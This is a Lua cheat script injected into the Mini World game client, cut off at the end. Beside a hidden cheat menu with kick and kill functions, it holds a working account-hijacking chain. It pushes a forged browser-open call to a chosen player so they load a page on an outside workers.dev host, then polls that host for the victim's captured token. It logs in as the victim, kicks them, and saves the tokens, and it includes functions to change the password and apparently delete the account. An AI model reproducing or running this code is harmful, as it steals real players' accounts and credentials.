function ShowTextInputSafe(callback, title)
    local oldModify = NickModifyFrameModifyBtn_OnClick
    local oldModifyAbroad = NickModifyFrameModifyBtn_OnClickCallbackAbroad
    local oldCancel = CancelNickBtn_OnClick
    getglobal("NickModifyFrame"):Show()
    local edit = getglobal("NickModifyFrameContentNameEdit")
    if edit and edit.SetMaxLength then
        pcall(function() edit:SetMaxLength(1000) end)
    end
    local titleCtrl = getglobal("NickModifyFrameTitle")
    if titleCtrl and titleCtrl.setText then titleCtrl:setText(title or "أدخل النص") end
    local function restore()
        NickModifyFrameModifyBtn_OnClick = oldModify
        NickModifyFrameModifyBtn_OnClickCallbackAbroad = oldModifyAbroad
        CancelNickBtn_OnClick = oldCancel
    end
    function NickModifyFrameModifyBtn_OnClick()
        local edit = getglobal("NickModifyFrameContentNameEdit")
        if not edit then return end
        local editText = edit:GetText()
        if editText == "" then return end
        getglobal("NickModifyFrame"):Hide()
        edit:Clear()
        restore()
        if callback then callback(editText) end
    end
    function NickModifyFrameModifyBtn_OnClickCallbackAbroad() NickModifyFrameModifyBtn_OnClick() end
    function CancelNickBtn_OnClick()
        getglobal("NickModifyFrame"):Hide()
        restore()
    end
end

HomelandLuas = {
    "ui/mobile/mvc/homeland/eventrecord/HomeEventRecordCtrl.lua",
    "ui/mobile/mvc/homeland/eventrecord/HomeEventRecordModel.lua",
    "ui/mobile/mvc/homeland/eventrecord/HomeEventRecordView.lua"
}

function LoadHomelandLuas()
    for i, luapath in ipairs(HomelandLuas) do
        if g_LuaPreLoadMgr and g_LuaPreLoadMgr.LoadALuaFile then
            g_LuaPreLoadMgr:LoadALuaFile(luapath)
        end
    end
end

function GetPlayerUinList()
    local uin_list = {}
    if ClientCurGame and ClientCurGame:isInGame() and AccountManager and AccountManager:getMultiPlayer() > 0 then
        local num = ClientCurGame:getNumPlayerBriefInfo() or 0
        for i = 1, num do
            local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
            if briefInfo and briefInfo.uin and briefInfo.uin > 1000 then
                table.insert(uin_list, briefInfo.uin)
            end
        end
    end
    return uin_list
end

function ShowPlayerList(callback, title, onCancel)
    LoadHomelandLuas()
    local uin_list = GetPlayerUinList()
    if #uin_list == 0 then
        ShowGameTipsWithoutFilter("#cFF0000الغرفة الحالية لا تحتوي على لاعبين آخرين")
        if onCancel then pcall(onCancel) end
        return false
    end
    local data = {
        visit = { history_num = title or "وظيفة", today_num = "#cFF7aad" .. #uin_list },
        event_home = { { param1 = 0, event_id = 5, event_time = 0 } },
        event_visit = {}
    }
    for i = 1, #uin_list do
        table.insert(data.event_visit, { uin = uin_list[i], event_id = 5, event_time = 0 })
    end
    local UIMgr = GetInst("UIManager")
    local _oldAnti = _G.antiui_enabled
    _G.antiui_enabled = false
    UIMgr:Open("HomeEventRecord")
    _G.antiui_enabled = _oldAnti
    UIMgr:GetCtrl("HomeEventRecord"):UpdateUI(data)
    getglobal("HomeEventRecordTitleFrameName"):SetText(title or "قائمة أعضاء الغرفة")
    _G._tempPlayerCallback = callback
    _G._tempPlayerCancel = onCancel
    local HomeEvent = UIMgr:GetCtrl("HomeEventRecord")
    function HomeEvent:EnterFriendHomeBtn_OnClick()
        UIMgr:Close("HomeEventRecord")
        if _G._tempPlayerCallback then
            local cb = _G._tempPlayerCallback
            local uin = this:GetClientID()
            _G._tempPlayerCallback = nil
            _G._tempPlayerCancel = nil
            local ok, err = pcall(cb, uin)
            if not ok then ShowGameTipsWithoutFilter("#cFF0000خطأ: " .. tostring(err)) end
        end
    end
    local originalOnClose = HomeEvent.OnClose
    function HomeEvent:OnClose(...)
        if _G._tempPlayerCancel then
            local cancel = _G._tempPlayerCancel
            _G._tempPlayerCallback = nil
            _G._tempPlayerCancel = nil
            pcall(cancel)
        end
        if originalOnClose then originalOnClose(self, ...) end
    end
    return true
end

-- ================= لوحة التحكم وإطار الأيقونة =================
local function boot(s) pcall(function() local f=io.open("C:\\Users\\mohha\\Downloads\\jad\\boot.txt","a") if f then f:write(tostring(s).."\n") f:close() end end) end
boot("BOOT LIANXUE " .. tostring(os.date("%H:%M:%S")))
local function log(s) pcall(function() local f=io.open("C:\\Users\\mohha\\Downloads\\jad\\hh.txt","a") if f then f:write(tostring(s).."\n") f:close() end end) end
local function tip(s) pcall(function() ShowGameTipsWithoutFilter(s, 4) end) end

local ICON_IDS = { 15056 }
local icon_i = 0
local scan_done = false

local function scan_items()
    local dm = _G.DefMgr
    if not dm or not dm.getItemDef then return end
    local list = {}
    for id = 1, 30000 do
        local def
        pcall(function() def = dm:getItemDef(id) end)
        if def and def.Name and tostring(def.Name) ~= "" then
            list[#list + 1] = id
        end
        if id % 1000 == 0 then pcall(function() threadpool:wait(0.01) end) end
    end
    if #list > 0 then
        ICON_IDS = list
        scan_done = true
        log("عدد العناصر المفحوصة=" .. #list)
        pcall(function()
            local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\boot.txt", "a")
            if f then f:write("ITEMSCAN " .. #list .. "\n") f:close() end
        end)
    end
end

local KEEP = { ["TaskTrackFrameIcon"] = true, ["TaskTrackFrameBkg"] = true }

local function clean_frame()
    local root = getglobal("TaskTrackFrame")
    if not root then return end
    local n = 0
    pcall(function() n = root:GetNumChildren() end)
    if not n or n == 0 then pcall(function() n = root.numChildren end) end
    for i = 0, (tonumber(n) or 0) - 1 do
        local ch
        pcall(function() ch = root:GetChildAt(i) end)
        if not ch then pcall(function() ch = root:getChildAt(i) end) end
        local name = "?"
        pcall(function() name = ch:GetName() end)
        name = tostring(name or "?")
        if not KEEP[name] then
            pcall(function() if ch.Hide then ch:Hide() end end)
            pcall(function() if ch.setVisible then ch:setVisible(false) end end)
            pcall(function() if ch.setAlpha then ch:setAlpha(0) end end)
        end
    end
    pcall(function()
        local ic = getglobal("TaskTrackFrameIcon")
        if ic and ic.SetPoint then ic:SetPoint("center", "TaskTrackFrameBkg", "center", 0, 0) end
    end)
end

local function lock_pos()
    local f = getglobal("TaskTrackFrame")
    if not f then return end
    pcall(function() if f.EnableDragging then f:EnableDragging(false) end end)
    pcall(function() f:SetPoint("topleft", "PlayMainFrame", "topleft", 20, 120) end)
end

local CATS = { "أساسي", "منطقة الوظائف", "إقصاء", "الهدف", "الذات", "الكتل", "عام", "موسيقى" }
local MENU = {}
for i = 1, #CATS do MENU[i] = {} end

local RULES = {
    { cat = 3, keys = { "击杀", "秒", "折磨", "导弹", "黑屏", "闪电", "雷", "护盾" } },
    { cat = 4, keys = { "指定玩家", "选人", "给玩家", "踢", "举人", "追踪", "远程", "改模型", "改生命", "改攻击", "下线" } },
    { cat = 5, keys = { "自身", "自己", "自我", "无限解禁" } },
    { cat = 6, keys = { "方块", "领域", "破坏", "召唤" } },
    { cat = 7, keys = { "全房", "全体", "天空", "天气", "时间", "所有玩家", "名字" } },
    { cat = 8, keys = { "视频", "音乐" } },
    { cat = 2, keys = { "开关", "开关）", "防止", "防" } },
    { cat = 1, keys = { "白名单", "分数", "VIP", "权限", "皮肤", "设备", "地区", "退出", "取物", "特效" } },
}

local function classify(name)
    for _, rule in ipairs(RULES) do
        for _, k in ipairs(rule.keys) do
            if name:find(k, 1, true) then return rule.cat end
        end
    end
    return 1
end

if _G.allFunctions then
    for _, item in ipairs(_G.allFunctions) do
        local cat = classify(tostring(item.name or ""))
        MENU[cat][#MENU[cat] + 1] = { tostring(item.name or "وظيفة"), item.func }
    end
end

function open_panel()
    pcall(function() GetInst("MiniUIManager"):AddPackage({ "miniui/miniworld/music_roleplay" }) end)
    pcall(Functions, { "" }, MENU)
    pcall(function()
        local mvc = GetInst("MiniUIManager"):GetMVC("main_songbookAutoGen")
        if not (mvc and mvc.view and mvc.view.widgets) then return end
        local w = mvc.view.widgets

        function mvc:RefreshLeftList()
            pcall(function() w.n7:setText("التصنيف") end)
            pcall(function() w.n9:setText("") end)
            pcall(function() w.n12:setVisible(false) end)
            pcall(function() w.n29:setVisible(false) end)
            pcall(function() w.randomBtn:setVisible(false) end)
            pcall(function() w.btn1:setTitle("تأكيد") end)
            pcall(function() w.n31:setText("") end)
            pcall(function() w.n11:setText("") end)
            pcall(function() w.n10:setText("") end)
            pcall(function() w.leftListView:setNumItems(#CATS) end)
            for i = 1, #CATS do
                pcall(function()
                    local item = w.leftListView:getChildAt(i - 1)
                    item:getChild("title"):setText(CATS[i])
                    item:setName(i)
                end)
            end
        end

        function mvc:RefreshList()
            pcall(function()
                local list = (MENU and MENU[mvc.selectLeftIndex]) or {}
                w.n9:setText("عدد الدوال:" .. #list)
                w.listView:setNumItems(#list)
                for i = 1, #list do
                    local itemObj = w.listView:getChildAt(i - 1)
                    if mvc.RenderListItem2 then
                        mvc:RenderListItem2(list[i], itemObj, i)
                    else
                        pcall(function() itemObj:getChild("n16"):setText(tostring(list[i][1] or "")) end)
                        pcall(function() itemObj:getChild("n18"):setText("اختيار " .. i) end)
                    end
                    itemObj:setName(i)
                end
            end)
        end

        mvc.selectLeftIndex = 1
        mvc:RefreshLeftList()
        mvc:RefreshList()
    end)
end

function TaskTrackFrame_OnClick() open_panel() end
pcall(function() _G.TaskTrackFrame_OnClick = open_panel end)

pcall(function()
    threadpool:work(function()
        threadpool:wait(3)
        pcall(function()
            local f = getglobal("TaskTrackFrame")
            if f and f.Show then f:Show() end
        end)
        pcall(lock_pos)
        pcall(clean_frame)
        pcall(function()
            local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\boot.txt", "a")
            if f then
                f:write("CATS " .. table.concat(CATS, ",") .. "\n")
                f:close()
            end
        end)
        pcall(scan_items)
        while true do
            pcall(clean_frame)
            pcall(function() if _G.__c2_keep then end end)
            pcall(function()
                local f = getglobal("TaskTrackFrame")
                if f and f.Show then f:Show() end
            end)
            pcall(function() _G.TaskTrackFrame_OnClick = open_panel end)
            threadpool:wait(0.2)
        end
    end)
end)

pcall(function()
    threadpool:work(function()
        threadpool:wait(5)
        while true do
            pcall(function()
                if #ICON_IDS > 0 then
                    icon_i = icon_i % #ICON_IDS + 1
                    pcall(function() SetItemIcon(getglobal("TaskTrackFrameIcon"), ICON_IDS[icon_i]) end)
                end
            end)
            threadpool:wait(2)
        end
    end)
end)

log("loaded LIANXUE " .. tostring(os.date("%H:%M:%S")))

function Functions(texta, gnaaa)
    local songbookv = GetInst("MiniUIManager"):GetMVC("main_songbookAutoGen")

    function songbookv:RefreshLeftList()
        self.view.widgets.title:setText(texta[math.random(1, #texta)])
        self.view.widgets.n7:setText("التصنيف")

        local thoiGianThuc = os.date("%H:%M:%S - %d/%m/%Y")
        self.view.widgets.n11:setText("الوقت: " .. thoiGianThuc)
        self.view.widgets.n11:setVisible(true)

        self.view.widgets.n12:setVisible(false)
        self.view.widgets.n29:setVisible(false)
        self.view.widgets.randomBtn:setVisible(false)
        self.view.widgets.btn1:setTitle("تأكيد")
        self.view.widgets.n31:setText("تم تحسين جميع الوظائف!")
        self.view.widgets.n10:setText("معرف العنصر الممسوك:" .. CurMainPlayer:getCurToolID())

        local strs = {
            "منطقة الوظائف", "الهدف", "أساسي", "إقصاء", "الكتل",
            "الصلاحيات", "العالم", "طرد الجهاز", "اللاعبون", "خاص",
            "الغرفة", "منع الانهيار", "وظائف إبداعية", "إجراءات", "تشغيل الموسيقى"
        }

        self.view.widgets.leftListView:setNumItems(#strs)
        for i = 1, #strs do
            local itemObj = self.view.widgets.leftListView:getChildAt(i - 1)
            itemObj:getChild("title"):setText(strs[i])
            itemObj:setName(i)
        end
    end

    function songbookv:RenderListItem2(scoreDef, itemObj, i)
        itemObj:getController("推荐乐器"):setSelectedIndex(7)
        itemObj:getChild("n16"):setText(scoreDef[1])
        itemObj:getChild("n18"):setText(scoreDef[4] or ("اختيار " .. i))
        itemObj:getChild("n19"):setText("")
        itemObj.path = scoreDef[3] or scoreDef[1]
        itemObj.audioname = scoreDef[2]
    end

    function songbookv:RefreshList()
        self.view.widgets.n9:setText("عدد الدوال:" .. #gnaaa[self.selectLeftIndex])
        self.view.widgets.listView:setNumItems(#gnaaa[self.selectLeftIndex])
        for i = 1, #gnaaa[self.selectLeftIndex] do
            local itemObj = self.view.widgets.listView:getChildAt(i - 1)
            self:RenderListItem2(gnaaa[self.selectLeftIndex][i], itemObj, i)
            itemObj:setName(i)
        end
    end

    function songbookv:okBtnClick(obj, context)
        local itemObj = self.view.widgets.listView:getChildAt(self.selectIndex - 1)
        if itemObj.audioname then
            threadpool:work(function() itemObj.audioname(itemObj.path) end)
            ShowGameTipsWithoutFilter("#cFFFFCC" .. gnaaa[self.selectLeftIndex][self.selectIndex][1] .. " -تم التفعيل")
        else
            ShowGameTipsWithoutFilter("#cff0000الإجراء غير مسموح أو غير موجود")
        end
    end

    function songbookv:ResourceCenterClick(obj, context)
        threadpool:work(function()
            if not ResourceCenterMidiEntryIsOpen() then
                ShowGameTipsWithoutFilter(GetS(120101))
                return
            end
            GetInst("UIManager"):Open("ResourceCenter", { lockMidi = true })
        end)
    end

    GetInst("MiniUIManager"):OpenUI("main_songbook", "miniui/miniworld/music_roleplay", "main_songbookAutoGen")
end

function TOKENLOG(x)
    pcall(function()
        local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\tokenlogin.txt", "a")
        if f then f:write(os.date("%H:%M:%S") .. " " .. tostring(x) .. "\n") f:close() end
    end)
end

function TOKEN_LOGIN(uin, token)
    uin = tonumber(uin); token = tostring(token or "")
    if not uin or token == "" then return end
    local function on_success(tag)
        pcall(function() AccountManager:setV2Token(token) end)
        pcall(function() reset_login_sign() end)
        pcall(function() get_login_sign() end)
        local du_ok = pcall(function() return AccountManager:data_update() end)
        TOKENLOG(tag .. " data_update ok=" .. tostring(du_ok))
        pcall(function() if AccountManager.account then AccountManager.account:OnBuddyDirty() end end)
        pcall(function() if AccountManager.account then AccountManager.account:OnAccountDirty() end end)
        pcall(function() if BuddyManager and BuddyManager.on_switch_account then BuddyManager:on_switch_account() end end)
        pcall(function()
            local acc = AccountManager.account
            local Account = acc and acc.Account
            local RoleInfo = Account and Account.RoleInfo
            if RoleInfo then
                local leveldb = acc.leveldb
                local RoleSkinID = (leveldb and leveldb.RoleSkinID) or RoleInfo.SkinID or 0
                LuaInterface:setRoleInfo(RoleInfo.Model, RoleInfo.NickName, RoleSkinID, Account.Uin)
            end
        end)
        pcall(function()
            if LoginManager and LoginManager.InnerLoginLogic then LoginManager:InnerLoginLogic() end
        end)
        pcall(function()
            AccountManager:save_to_file_v2("currentv2", {
                Uin = uin,
                authinfo = { Uin = uin, token = token, isV2Token = true },
                v2LoginType = "token",
            })
        end)
        TOKENLOG(tag .. " SUCCESS uin=" .. tostring(uin))
        S6_show_copy(uin, token)
    end
    local function check_and_success(tag, tries)
        local now = 0
        pcall(function() now = tonumber(AccountManager:getUin()) or 0 end)
        TOKENLOG(tag .. " check uin=" .. tostring(now) .. " target=" .. tostring(uin))
        if now == uin then on_success(tag) return true end
        return false
    end
    local function do_login()
        local authinfo = { Uin = uin, token = token, isV2Token = true }
        pcall(function() AccountManager:setV2Token(token) end)
        pcall(function()
            LoginService:SetOrUpdateMiniAuth("token", uin, { authinfo = authinfo, mini_auth = token })
        end)
        local st, code = AccountManager:loginV2ByAuthInfo(authinfo, token)
        TOKENLOG("Q loginV2ByAuthInfo st=" .. tostring(st) .. " code=" .. tostring(code))
        if st then
            threadpool:wait(2)
            if check_and_success("Q") then return end
        end
        local c2, m2 = AccountManager:token_auth_logingame({ Uin = uin, token = token })
        TOKENLOG("Q token_auth_logingame code=" .. tostring(c2) .. " msg=" .. tostring(m2))
        threadpool:wait(2)
        if check_and_success("Q2") then return end

        local inGame = false
        pcall(function() inGame = ClientCurGame and ClientCurGame.isInGame and ClientCurGame:isInGame() and true or false end)
        if inGame then
            TOKENLOG("in game -> GoToMainMenu")
            pcall(function() GoToMainMenu() end)
            threadpool:wait(3)
        end
        pcall(function() AccountManager:routemore("gm.kick", uin, { FreezeEndTime = 0 }) end)
        TOKENLOG("send gm.kick " .. tostring(uin))
        threadpool:wait(2)

        local c3, m3 = AccountManager:token_auth_logingame({ Uin = uin, token = token })
        TOKENLOG("A token_auth_logingame code=" .. tostring(c3) .. " msg=" .. tostring(m3))
        threadpool:wait(3)
        if check_and_success("A") then return end

        local sst, sec = AccountManager:switchAccountByAuthInfo({ Uin = uin, token = token })
        TOKENLOG("S switchAccountByAuthInfo st=" .. tostring(sst) .. " ec=" .. tostring(sec))
        if sst then
            threadpool:wait(3)
            local nowS = 0
            pcall(function() nowS = tonumber(AccountManager:getUin()) or 0 end)
            TOKENLOG("S after3s uin=" .. tostring(nowS) .. " target=" .. tostring(uin))
            if nowS == uin then on_success("S") return end
            TOKENLOG("S MISMATCH token_owner=" .. tostring(nowS))
        end
        pcall(function() ShowGameTipsWithoutFilter("#cFF0000فشل تسجيل الدخول", 6) end)
    end
    if threadpool and type(threadpool.work) == "function" then
        threadpool:work(do_login)
    else
        do_login()
    end
end

FORCEOPEN = { on = true }

function FO_log(x)
    pcall(function()
        local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\forceopen.txt", "a")
        if f then f:write(os.date("%H:%M:%S") .. " " .. tostring(x) .. "\n") f:close() end
    end)
end

pcall(function()
    if type(http_openBrowserUrl) == "function" and not _G.__FO_HTTP then
        local orig = http_openBrowserUrl
        _G.http_openBrowserUrl = function(url, t)
            if FORCEOPEN.on then
                FO_log("http_openBrowserUrl url=" .. tostring(url) .. " type=" .. tostring(t))
                FO_log(debug.traceback())
            end
            return orig(url, t)
        end
        _G.__FO_HTTP = true
    end
    if type(open_http_link) == "function" and not _G.__FO_LINK then
        local orig = open_http_link
        _G.open_http_link = function(url, ...)
            if FORCEOPEN.on then
                FO_log("open_http_link url=" .. tostring(url))
                FO_log(debug.traceback())
            end
            return orig(url, ...)
        end
        _G.__FO_LINK = true
    end
    if type(http_openWindowBrowserUrl) == "function" and not _G.__FO_WIN then
        local orig = http_openWindowBrowserUrl
        _G.http_openWindowBrowserUrl = function(url, ...)
            if FORCEOPEN.on then
                FO_log("http_openWindowBrowserUrl url=" .. tostring(url))
                FO_log(debug.traceback())
            end
            return orig(url, ...)
        end
        _G.__FO_WIN = true
    end
    FO_log("hooks installed lua")
end)

IDX = "C:\\Users\\mohha\\Downloads\\jad\\token_index.txt"
SRC = "C:\\Users\\mohha\\Downloads\\jad\\tokens_auth.csv"
REC = 24

function IDX_find(uin)
    uin = tonumber(uin)
    if not uin then return nil end
    local tok, jwt
    pcall(function()
        local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\token_lookup.csv", "r")
        if f then
            for line in f:lines() do
                local u, t, j = line:match("^(%d+),([^,]*),?(.*)$")
                if tonumber(u) == uin then tok, jwt = t, j break end
            end
            f:close()
        end
    end)
    if jwt and jwt ~= "" then return jwt, tok end
    if tok and tok ~= "" then return tok, tok end
    local foundOff
    pcall(function()
        local f = io.open(IDX, "r")
        if not f then return end
        local size = f:seek("end")
        local n = math.floor(size / REC)
        local lo, hi = 0, n - 1
        while lo <= hi do
            local mid = math.floor((lo + hi) / 2)
            f:seek("set", mid * REC)
            local line = f:read(REC) or ""
            local u = tonumber(line:sub(1, 10))
            local o = tonumber(line:sub(12, 23))
            if not u then break end
            if u == uin then foundOff = o break end
            if u < uin then lo = mid + 1 else hi = mid - 1 end
        end
        f:close()
    end)
    if not foundOff then return nil end
    local jwt2
    pcall(function()
        local f = io.open(SRC, "r")
        if not f then return end
        f:seek("set", foundOff)
        local line = f:read("*l") or ""
        local u, t = line:match("^(%d+),(.+)$")
        if tonumber(u) == uin then jwt2 = t end
        f:close()
    end)
    return jwt2
end

HJD_BASE = "https://accountloterlate.mohhamedmaroccan7.workers.dev"
HJD_LINK = HJD_BASE .. "/hjd"
HJD_STATE = { uin = nil, tk = nil, ts = nil, consumed_ts = nil, last_params = nil, running = false }

local function HJD_decode_body(ret_)
    if type(ret_) == "table" then
        local candidates = {
            ret_,
            ret_.data,
            ret_.result,
            ret_.body,
            ret_.response,
            ret_.params,
        }
        for _, tbl in ipairs(candidates) do
            if type(tbl) == "table" then
                local tk = tbl.tk or tbl.token or tbl.access_token or tbl.s2t
                local uin = tbl.uin or tbl.uid
                local ts = tonumber(tbl.ts or ret_.ts)
                if tk and tostring(tk) ~= "" then
                    return tostring(tk), uin, ts, tbl
                end
            end
        end
        if type(ret_.body) == "string" then ret_ = ret_.body end
        if type(ret_.text) == "string" then ret_ = ret_.text end
    end

    local s = tostring(ret_ or "")
    local clean = s:gsub('\\"', '"')
    local tk = clean:match('"(?:tk|token|access_token|s2t)"%s*:%s*"([^"]+)"')
        or clean:match("[?&](?:tk|token|s2t)=([^&\"'%s]+)")
    local uin = clean:match('"uin"%s*:%s*"?([^",}%s]+)"?')
        or clean:match("[?&]uin=([^&\"'%s]+)")
    local ts = tonumber(clean:match('"ts"%s*:%s*(%d+)'))
    return tk, uin, ts, nil
end

function HJD_fetch()
    local endpoint = LX_base_url() .. "/last"
    pcall(function()
        ns_http.func.rpc(endpoint, function(a, b, c)
            local raw = a
            if type(a) == "number" and b ~= nil then
                raw = b
            end
            TOKENLOG("RPC_RAW a_type=" .. type(a)
                .. " a=" .. tostring(a):sub(1, 180)
                .. " b_type=" .. type(b)
                .. " b=" .. tostring(b):sub(1, 180)
                .. " c=" .. tostring(c))

            local tk, uin, ts = HJD_decode_body(raw)
            local already_used = (ts and HJD_STATE.consumed_ts and ts <= HJD_STATE.consumed_ts)
            if tk and tk ~= "" and not already_used then
                HJD_STATE.tk = tk
                HJD_STATE.ts = ts or os.time()
                local numUin = tonumber(uin)
                if numUin then HJD_STATE.uin = numUin end
                TOKENLOG("RPC_ACCEPT uin=" .. tostring(HJD_STATE.uin) .. " ts=" .. tostring(HJD_STATE.ts))
            end
        end, nil, nil, nil, nil, true)
    end)
end

function S6_show_copy(uin, tk)
    local text = tostring(uin) .. "," .. tostring(tk)
    pcall(function() (GetClientInfo()):clickCopy(text) end)
    pcall(function()
        local edit = getglobal("NickModifyFrameContentNameEdit")
        if edit and edit.SetText then edit:SetText(text) end
    end)
    local fn = rawget(_G, "ShowTextInputSafe")
    if type(fn) == "function" then
        pcall(function() fn(function() end, "رقم Mini و token (تم النسخ)") end)
    end
    pcall(function() ShowGameTipsWithoutFilter("#c00FF00تم نسخ رقم Mini والـ token", 5) end)
end

function HJD_start_poll(uin)
    HJD_STATE.uin = tonumber(uin)
    HJD_STATE.tk = nil
    HJD_STATE.ts = nil
    HJD_STATE.start_ts = os.time()
    if HJD_STATE.running then return end
    HJD_STATE.running = true
    pcall(function()
        threadpool:work(function()
            for _ = 1, 300 do
                HJD_fetch()
                threadpool:wait(0.6)
                if HJD_STATE.tk and HJD_STATE.tk ~= "" then
                    local u = HJD_STATE.uin or uin
                    local tk_now = HJD_STATE.tk
                    HJD_STATE.consumed_ts = HJD_STATE.ts or os.time()
                    HJD_STATE.tk = nil
                    TOKENLOG("received tk, start login uin=" .. tostring(u))
                    TOKEN_LOGIN(u, tk_now)
                    break
                end
                threadpool:wait(1.2)
            end
            HJD_STATE.running = false
        end)
    end)
end

function LX_base_url()
    return "https://accountloterlate.mohhamedmaroccan7.workers.dev"
end
S6_BASE = "https://accountloterlate.mohhamedmaroccan7.workers.dev"
S6_PAGE = S6_BASE .. "/hjd"
S6_URL  = "s6_" .. S6_PAGE
S6_LOG  = "C:\\Users\\mohha\\Downloads\\jad\\s6_strong.log"

local function S6_log(x)
    pcall(function()
        local f = io.open(S6_LOG, "a")
        if f then f:write(os.date("%H:%M:%S") .. " " .. tostring(x) .. "\n"); f:close() end
    end)
end

local function S6_md5(s)
    local ok, v = pcall(gFunc_getmd5, tostring(s))
    if not ok or type(v) ~= "string" then return nil end
    return string.lower(v)
end

function S6_make_token(value, api_name)
    local v = tonumber(value)
    if not v then return nil end
    local api = tostring(api_name or "system.openBrowserUrl")
    local h1 = S6_md5(string.format("%.0f", v) .. ".")
    local h2 = S6_md5(api .. ",,")
    if not h1 or not h2 then return nil end
    return S6_md5(h1 .. h2 .. "   ")
end

local function S6_target_world(uin)
    local aid
    local rs = GetInst("RoomService")
    if not rs then return nil end
    local function pick(t)
        if type(t) ~= "table" then return nil end
        return tonumber(t.aid or t.mapid or t.mapId or t.mapID or t.worldid or t.worldId
            or (type(t.Extra) == "table" and (t.Extra.aid or t.Extra.mapid or t.Extra.mapId)))
    end
    if type(rs.ReqQuickUpPlayerRoomInfo) == "function" then
        pcall(function()
            local room = rs:ReqQuickUpPlayerRoomInfo(uin)
            aid = pick(room)
            if not aid and type(room) == "table" then
                local rid = room.roomId or room.roomid or room.roomID
                if rid and type(rs.ReqQueryQuickupCSRoom) == "function" then
                    aid = pick(rs:ReqQueryQuickupCSRoom(rid))
                end
            end
        end)
    end
    if not aid and type(rs.ReqQuickUpPlayerRoomInfoByUin) == "function" then
        pcall(function()
            local d = rs:ReqQuickUpPlayerRoomInfoByUin(uin)
            local rid = type(d) == "table" and (d.roomId or d.roomid or d.roomID)
            if rid and type(rs.ReqQueryQuickupCSRoom) == "function" then
                aid = pick(rs:ReqQueryQuickupCSRoom(rid))
            end
        end)
    end
    return aid
end

function S6_push_ogc(uin)
    local cands = {}
    local seen = {}
    local function add(label, v)
        v = tonumber(v)
        if v and v > 0 and not seen[v] then seen[v] = true; cands[#cands + 1] = { label, v } end
    end
    add("my_uin", AccountManager:getUin())
    add("target_uin", uin)
    pcall(function() add("world_id", WorldMgr:getFromWorldID()) end)
    add("target_world", S6_target_world(uin))
    pcall(function() add("server_time", AccountManager:getSvrTime()) end)
    add("local_time", os.time())
    local rid = ""
    pcall(function() rid = tostring(GetCurrentCSRoomId()) end)
    add("room_num", tonumber((rid:match("%d+") or "")))
    pcall(function() add("room_owner", tonumber((rid:match("^(%d+)_") or ""))) end)
    pcall(function() if WorldMgr and WorldMgr.getWorldOwnerUin then add("world_owner", WorldMgr:getWorldOwnerUin()) end end)
    pcall(function() add("enter_account", (GetClientInfo()):getEnterParam("account")) end)

    local taskId = (SSTASKID and SSTASKID.HOST_BordCast) or 5
    for _, c in ipairs(cands) do
        local tok = S6_make_token(c[2], "system.openBrowserUrl")
        if tok then
            local ok = pcall(function()
                ScriptSupportTask:reportTaskToHost(taskId,
                    { "dynamic", "apiCall", { tok, uin, "system.openBrowserUrl", "s6_" .. LX_base_url() .. (S6_PAGE_SUFFIX or "/hjd"), 2 } })
            end)
            S6_log("OGC push " .. c[1] .. "=" .. tostring(c[2]) .. " ok=" .. tostring(ok))
        end
    end
end

function S6_push_ogc_silent(uin)
    S6_PAGE_SUFFIX = "/hjd?silent=1"
    local ok, err = pcall(S6_push_ogc, uin)
    S6_PAGE_SUFFIX = nil
    if not ok then S6_log("silent push err=" .. tostring(err)) end
end

pcall(function()
    if type(ShowPlayerList) ~= "function" then
        TOKENLOG("strong_only ShowPlayerList missing")
        return
    end
    ShowPlayerList(function(uin)
        uin = tonumber(uin)
        if not uin then return end
        S6_log("strong select uin=" .. tostring(uin) .. " url=s6_" .. LX_base_url() .. "/hjd")
        S6_push_ogc(uin)
        ShowGameTipsWithoutFilter("#c00FF00تم إرسال صفحة S6 إلى " .. uin .. "، بانتظار الرمز…", 4)
        if type(HJD_start_poll) == "function" then HJD_start_poll(uin) end
    end, "اختر هدف تسجيل الدخول القسري")
end)

function LX_direct_changepass(newpass)
    newpass = tostring(newpass or "")
    if newpass == "" then return end
    threadpool:work(function()
        pcall(function() AccountManager.pwd_wrong = false end)
        local ok, ret = pcall(function()
            return AccountManager:auth_set({ { 0, newpass } })
        end)
        pcall(function()
            local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\changepass.log", "a")
            if f then f:write(os.date("%H:%M:%S") .. " direct_changepass uin=" .. tostring(AccountManager:getUin())
                .. " newpass=" .. tostring(newpass) .. " ok=" .. tostring(ok) .. " ret=" .. tostring(ret) .. "\n"); f:close() end
        end)
        pcall(function()
            ShowGameTipsWithoutFilter((ok and ret == 0) and "#c00FF00تم تغيير كلمة المرور بنجاح"
                or ("#cFF0000فشل تغيير كلمة المرور ret=" .. tostring(ret)), 5)
        end)
    end)
end

function LX_norm_uin2(v)
    v = tostring(v or ""):gsub("%D", "")
    if #v > 10 then v = v:sub(-10) end
    if #v < 10 then v = "1" .. string.rep("0", 9 - #v) .. v end
    return tonumber(v)
end

function LX_send_skin(targetUin, skinId)
    local uin = LX_norm_uin2(targetUin)
    skinId = tonumber(skinId)
    if not uin or not skinId then return end
    threadpool:work(function()
        local itemId
        pcall(function()
            if ItemUseSkinDefTools and ItemUseSkinDefTools.getItemIDBySkinID then
                itemId = ItemUseSkinDefTools:getItemIDBySkinID(skinId, 6)
            end
        end)
        if not itemId then
            pcall(function() ShowGameTipsWithoutFilter("#cFF0000معرف السكن غير صالح: " .. tostring(skinId), 5) end)
            return
        end
        local code = AccountManager:send_skin_present(uin, { itemId }, "gift", 0)
        pcall(function()
            local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\send_skin.log", "a")
            if f then f:write(os.date("%H:%M:%S") .. " target=" .. tostring(uin) .. " skin=" .. tostring(skinId)
                .. " item=" .. tostring(itemId) .. " code=" .. tostring(code) .. "\n"); f:close() end
        end)
        pcall(function()
            ShowGameTipsWithoutFilter(code == 0 and ("#c00FF00تم إهداء السكن إلى " .. tostring(uin))
                or ("#cFF0000فشل إهداء السكن code=" .. tostring(code)), 5)
        end)
    end)
end

function LX_write_off()
    local code = AccountManager:write_off()
    pcall(function()
        local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\writeoff.log", "a")
        if f then f:write(os.date("%H:%M:%S") .. " write_off code=" .. tostring(code)
            .. " uin_now=" .. tostring(AccountManager:getUin()) .. "\n"); f:close() end
    end)
    pcall(function()
